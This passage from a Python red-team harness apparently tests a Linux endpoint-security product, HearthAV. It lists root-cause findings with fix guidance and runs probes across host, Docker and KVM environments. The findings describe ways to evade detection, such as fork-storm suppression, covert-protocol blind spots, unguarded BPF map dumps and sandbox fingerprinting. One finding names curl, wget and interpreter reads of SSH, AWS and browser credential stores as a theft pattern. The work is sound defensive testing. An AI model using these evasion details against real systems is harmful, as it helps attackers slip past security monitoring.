                "Single-file bind mounts inside `ProtectHome=read-only` fail `mkstemp(dir=path.parent)` with `EROFS` and `rename()` with `EBUSY`. "
                "Either teach `PersistenceHealer` to safely overwrite single-file bind-mounted rc files in-place (`O_WRONLY|O_NOFOLLOW|O_TRUNC` + `fsync` after verifying inode identity) "
                "AND make `scoped_heal_writable()` verify parent-dir writability for atomic targets, AND add missing `ReadWritePaths=` directories (`~/.ssh`, `~/.local/share`, `~/.config/fish`, `~/.local/lib`, `~/.claude`, `~/.cursor`, `~/.config/Code/User`, `~/.mozilla/native-messaging-hosts`) "
                "or provision decoys/persistence healing via a dedicated root-brokered helper."
            ),
        },
        {
            "id": "RC-06",
            "severity": "HIGH",
            "workstream": "1C",
            "title": "Incomplete cross-process 8-cue wiring, write-only WallWatchIoc, 64-slot FIFO hold eviction, and Role::Developer non-MEMFD exfil/flood bypass",
            "location": "HearthAV/src/monitoring/hearth_mesh.py:1502-1624,1772-1800; HearthAV/core/crates/hearth-wall/src/{lib.rs:166-205,350-391,policy.rs:168-174,244-266,scope.rs:152-153}",
            "exploit_poc": " | ".join(filter(None, [
                results.get("RT-1C-01", {}).get("evidence", ""),
                results.get("RT-1C-02", {}).get("evidence", ""),
                results.get("RT-1C-03", {}).get("evidence", ""),
            ])),
            "fix_guidance": (
                "(1) Handle `cue.mem_inspect`, `cue.probe_scan`, `cue.immune_pre_shadow`, and `cue.deception_arm_lure` directly in `monitor.py` / `hearth_mesh.dispatch_monitor_signal` instead of dropping them in `observation_from_alert`; "
                "(2) Wire `monitor.wall_cue_sink` over an authenticated IPC channel to `hearthd` so Python-originated `wall_egress_*` / `wall_watch_ioc` cues reach `hearth-wall`; "
                "(3) Consult `self.watch_iocs` in `Engine::event()`/`Engine::sample()` (e.g., matching destination IP/port hash to elevate scrutiny); "
                "(4) Partition or protect high-severity `WallEgressHold` entries from unverified decoy eviction (per-UID quotas / priority pinning); "
                "(5) Stop granting `Role::Developer` blanket `benign_role` exemption to `INTERPRETER` processes (`/usr/bin/python3`, `node`, `curl`, `wget`) when corroborated with `Sensitive` credential reads (`~/.ssh`, `~/.aws`, browser stores) or `FLOOD_BACKPRESSURE`."
            ),
        },
        {
            "id": "RC-07",
            "severity": "CRITICAL",
            "workstream": "1D",
            "title": "Incomplete UID 60000..65533 expansion across 21 downstream enforcement/control files silently drops systemd-homed and DynamicUser actions",
            "location": "HearthAV/core/bins/hearthd/src/wall/responses.rs:42; HearthAV/core/bpf/sock_kill.bpf.c:54; HearthAV/core/crates/hearth-bpf/src/{apps.rs:6,live/wall.rs:460,live/wall_actor.rs:100,live/handover.rs:130}; HearthAV/core/crates/hearth-fusion/src/{journal.rs:136,checkpoint.rs:352}; HearthAV/src/audit_policy/guard.py:47; HearthAV/src/setup/setup_core.py:682",
            "exploit_poc": results.get("RT-1D-01", {}).get("evidence", ""),
            "fix_guidance": (
                "Centralize the interactive/homed UID range (`1000..65534`, excluding `65534` nobody) in `hearth-abi` (`MIN_USER_UID`/`MAX_USER_UID_EXCL`), `hearth_abi.h`, and `guard.CORE_UID`, "
                "and update ALL 15 remaining hardcoded `1000..60000`/`59999` checks (`wall/responses.rs`, `sock_kill.bpf.c`, `hearth-bpf/live/{wall,wall_actor,handover,apps}.rs`, `hearth-netlink/apps.rs`, "
                "`hearth-fusion/{checkpoint,journal}.rs`, `hearthd/{gate.rs,gate/scope.rs,gate/watch.rs,zones.rs}`, `hearth-ctl/{defenses.rs,main.rs}`, `guard.py`, `setup_core.py`, `confinement/`). Add an end-to-end UID 60513 test covering ABI -> Wall -> Responses::plan -> sock_kill."
            ),
        },
        {
            "id": "RC-08",
            "severity": "HIGH",
            "workstream": "1D",
            "title": "Multi-lineage fork-storm evades 32-slot Space-Saving FloodAttributor to trigger 120s global suppression + sensor.bpf.c frames innocent victims & leaves RATE_SENSITIVE_FILE uncapped per-UID",
            "location": "HearthAV/core/crates/hearth-wall/src/{flood.rs:9-178,lib.rs:288-302}; HearthAV/core/bpf/sensor.bpf.c:105-146",
            "exploit_poc": " | ".join(filter(None, [
                results.get("RT-1D-02", {}).get("evidence", ""),
                results.get("RT-1D-03", {}).get("evidence", ""),
            ])),
            "fix_guidance": (
                "(1) Track per-UID aggregate burst & per-parent/cgroup-ancestry attribution alongside per-lineage Space-Saving so a multi-child fork storm under the same UID/cgroup triggers per-cgroup/per-UID backpressure instead of global `self.loss = true` that blinds all accounts for 120s; "
                "(2) In `sensor.bpf.c:145`, when `uid_telemetry_rate` trips, emit `sat.ino = 0` (triggering userspace heavy-hitter lookup) instead of stamping the current unlucky task's lineage (which frames innocent apps!); only stamp `sat.ino = task_lineage` when per-task `telemetry_rate` trips; "
                "(3) Apply a generous but bounded per-UID cap (e.g., 1024/s) on `RATE_SENSITIVE_FILE` or route sensitive opens to `rb_priority` with per-lineage coalescing so 50 forked tasks cannot starve `rb_telemetry`."
            ),
        },
        {
            "id": "RC-09",
            "severity": "MEDIUM",
            "workstream": "1D",
            "title": "self.bpf.c omits BPF_MAP_GET_FD_BY_ID/BPF_LINK_UPDATE/BPF_PROG_ATTACH/BPF_PROG_TYPE_SYSCALL & covert-protocol events (protocol==0) are dropped by hearth-wall",
            "location": "HearthAV/core/bpf/self.bpf.c:43-99; HearthAV/core/bpf/sensor.bpf.c:793; HearthAV/core/crates/hearth-wall/src/lib.rs:457",
            "exploit_poc": results.get("RT-1D-04", {}).get("evidence", ""),
            "fix_guidance": (
                "(1) Extend `self.bpf.c:guard_request` to guard `BPF_MAP_GET_FD_BY_ID` (protecting `hw_mirage_cfg` secret SipHash keys from unauthorized dump), `BPF_LINK_UPDATE`, `BPF_LINK_DETACH`, `BPF_PROG_ATTACH`, `BPF_PROG_DETACH`, and `BPF_OBJ_GET`, and add `BPF_PROG_TYPE_SYSCALL` and cgroup/lwt prog types to `is_audited_bpf_prog`; "
                "(2) Instrument `AF_PACKET`/`AF_XDP`/`AF_VSOCK` in `sensor.bpf.c:793` and handle covert-protocol (`protocol == 0` / raw/ICMP/GRE/SCTP/ESP) events in `hearth-wall/src/lib.rs:457` instead of silently returning."
            ),
        },
        {
            "id": "RC-10",
            "severity": "HIGH",
            "workstream": "1E",
            "title": "Quiet Shield packaging gaps, fresh --quiet-shield enables Enhanced instead of Balanced, existing user opt-outs overwritten, unconditional sysctl write, and yama.ptrace_scope=2 developer breakage",
            "location": "HearthAV/src/audit_policy/guard.py:48-112; HearthAV/packaging/{package.py,portable.py,build-setup.py}; HearthAV/src/setup/{setup_desktop.py:538-547,setup_plan.py:606-622,setup_core.py:650}; install-hearthav.sh:4078-4091; HearthAV/system/90-hearthav-quiet-shield.conf:8-9",
            "exploit_poc": " | ".join(filter(None, [
                results.get("RT-1E-01", {}).get("evidence", ""),
                results.get("RT-1E-02", {}).get("evidence", ""),
                results.get("RT-1E-03", {}).get("evidence", ""),
            ])),
            "fix_guidance": (
                "(1) Ship `90-hearthav-quiet-shield.conf` in `guard.SOURCES` (`.deb`), `portable.sources()`, and `build-setup.py:desktop_sources()`; "
                "(2) Fix `setup_desktop.py:538-547` so `choice()` separates `default_fresh` from `saved_previous` (fresh `--quiet-shield` -> `enhanced=False, immune_heal=True`; existing `saved=True` -> ALWAYS preserve `current[...]` unless explicit CLI flag overrides); "
                "(3) In `setup_plan.apply_quiet_shield_args`, preserve existing saved `wall`/`gate` opt-outs on upgrade; "
                "(4) Pass explicit `install_sysctl: bool` into `setup_core.publish_ready()` (respecting `--no-sysctl` and non-Quiet-Shield opt-outs) and let `install-hearthav.sh` update managed drop-ins cleanly when checksum differs; "
                "(5) Lower `kernel.yama.ptrace_scope` from `2` to `1` (restricted ptrace — preserves developer `gdb`/`strace`/IDE debugging while blocking cross-tree credential scraping) and `kernel.io_uring_disabled` from `2` to `1` (blocks unprivileged `io_uring` without breaking privileged QEMU/DB services)."
            ),
        },
        {
            "id": "RC-11",
            "severity": "LOW",
            "workstream": "1A",
            "title": "Static microVM Firefox canary fingerprint tells in hearthshell_detonate.py",
            "location": "HearthAV/src/hearthshell/hearthshell_detonate.py:185-197",
            "exploit_poc": results.get("RT-1A-04", {}).get("evidence", ""),
            "fix_guidance": (
                "Derive the microVM Firefox canary login hostname, full RFC 4122 UUID v4 GUID (no fixed `-4b8e-91c2-a7d0-0f1e2d3c4b5a}` suffix), "
                "and `timesUsed` count dynamically from the per-detonation CSPRNG seed so sandbox-aware payloads cannot fingerprint HearthShell."
            ),
        },
    ]
    return [rc for rc in catalog if rc["id"] in broken_rcs]


def main() -> int:
    ap = argparse.ArgumentParser(description="Quiet Shield v1 Independent Red-Team Suite (Law 4)")
    ap.add_argument("--kvm-worker", action="store_true", help="Internal mode: run KVM-side probes and emit JSON")
    ap.add_argument("--output", default=str(DEFAULT_REPORT_PATH), help="Output JSON report path")
    args = ap.parse_args()

    if args.kvm_worker:
        res = run_kvm_worker()
        print("RT_KVM_JSON:" + json.dumps(res, sort_keys=True))
        return 0

    probes = build_probe_catalog()
    overlap, master_count = verify_zero_sha256_overlap(probes)
    print(f"[Law 4] Catalog built: {len(probes)} probes | SHA-256 overlap with {master_count}-item master corpus: {overlap}")

    all_results: dict[str, dict[str, Any]] = {}

    print("[Law 4] Running Modality 1: Host Python + ssh-keygen + packaging audit...")
    all_results.update(run_host_python_probes())

    print("[Law 4] Running Modality 2: Host C11 harnesses (gate.bpf.c, wall_xdp.bpf.c, sensor.bpf.c)...")
    c11_res = run_host_c11_probes()
    xdp_c11 = c11_res.pop("_xdp_c11_part")
    all_results.update(c11_res)

    print("[Law 4] Running Modality 3: Offline Docker Rust probes (hearthav-lab:phase3, /repo:ro)...")
    all_results.update(run_docker_rust_probes(xdp_c11))

    print("[Law 4] Running Modality 4: Air-gapped Linux 6.8 KVM worker via vm_runner.py...")
    kvm_cmd = [
        sys.executable,
        str(HEARTH_ROOT / "tests/vm/hearthshell_vm_lab/vm_runner.py"),
        "exec",
        "--timeout", "120",
        "--cmd", "python3 /workspace/research/quiet_shield_v1/redteam/run_rt_law4.py --kvm-worker",
    ]
    kvm_proc = subprocess.run(kvm_cmd, cwd=REPO_ROOT, capture_output=True, text=True, timeout=180)
    kvm_line = next((ln for ln in kvm_proc.stdout.splitlines() if ln.startswith("RT_KVM_JSON:")), None)
    if kvm_proc.returncode != 0 or kvm_line is None:
        raise RuntimeError(f"KVM worker failed (rc={kvm_proc.returncode}):\n{kvm_proc.stdout[-2000:]}\n{kvm_proc.stderr[-2000:]}")
    all_results.update(json.loads(kvm_line.split("RT_KVM_JSON:", 1)[1]))

    # Assemble final probe records
    probe_records: list[dict[str, Any]] = []
    probes_defended = 0
    probes_broken = 0
    adv_total = adv_defended = adv_broken = 0
    bt_total = bt_passed = 0

    for p in probes:
        r = all_results[p["id"]]
        rec = {
            **p,
            "defended": bool(r["defended"]),
            "passed": bool(r["passed"]),
            "root_cause_id": r.get("root_cause_id"),
            "evidence": r["evidence"],
        }
        probe_records.append(rec)
        if p["probe_type"] == "benign_twin":
            bt_total += 1
            if rec["passed"]:
                bt_passed += 1
                probes_defended += 1
            else:
                probes_broken += 1
        else:
            adv_total += 1
            if rec["defended"]:
                adv_defended += 1
                probes_defended += 1
            else:
                adv_broken += 1
                probes_broken += 1

    root_causes = build_root_causes(all_results)
    crit_count = sum(1 for rc in root_causes if rc["severity"] == "CRITICAL")
    high_count = sum(1 for rc in root_causes if rc["severity"] == "HIGH")
    if probes_broken == 0 and bt_passed == bt_total:
        verdict = "ACCEPT"
    else:
        verdict = "REVISE"

    report = {
        "round": "Law4-R1",
        "commit": "6d87405",
        "verdict": verdict,
        "total_probes": len(probe_records),
        "probes_defended": probes_defended,
        "probes_broken": probes_broken,
        "adversarial_total": adv_total,
        "adversarial_defended": adv_defended,
        "adversarial_broken": adv_broken,
        "benign_twins_passed": bt_passed,
        "benign_twins_total": bt_total,
        "sha256_overlap_with_master": overlap,
        "master_corpus_items_checked": master_count,
        "severity_summary": {
            "CRITICAL": crit_count,
            "HIGH": high_count,
            "MEDIUM": sum(1 for rc in root_causes if rc["severity"] == "MEDIUM"),
            "LOW": sum(1 for rc in root_causes if rc["severity"] == "LOW"),
        },
        "probes": probe_records,
        "root_causes": root_causes,
    }

    out_path = Path(args.output)
    out_path.parent.mkdir(parents=True, exist_ok=True)
    out_path.write_text(json.dumps(report, indent=2) + "\n", encoding="utf-8")

    print(
        f"\n[Law 4] VERDICT={verdict} | total={len(probe_records)} | defended={probes_defended} | "
        f"broken={probes_broken} (adv {adv_broken}/{adv_total} broken, benign twins {bt_passed}/{bt_total} passed) | "
        f"root_causes={len(root_causes)} (CRIT={crit_count}, HIGH={high_count}) | sha256_overlap={overlap}"
    )
    for rec in probe_records:
        tag = "DEFENDED" if rec["defended"] else f"BROKEN({rec['root_cause_id']})"
        if rec["probe_type"] == "benign_twin":
            tag = "TWIN_PASS" if rec["passed"] else "TWIN_FAIL"
        print(f"  [{tag:14s}] {rec['id']} ({rec['workstream']} / {rec['execution_env']}): {rec['evidence'][:140]}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
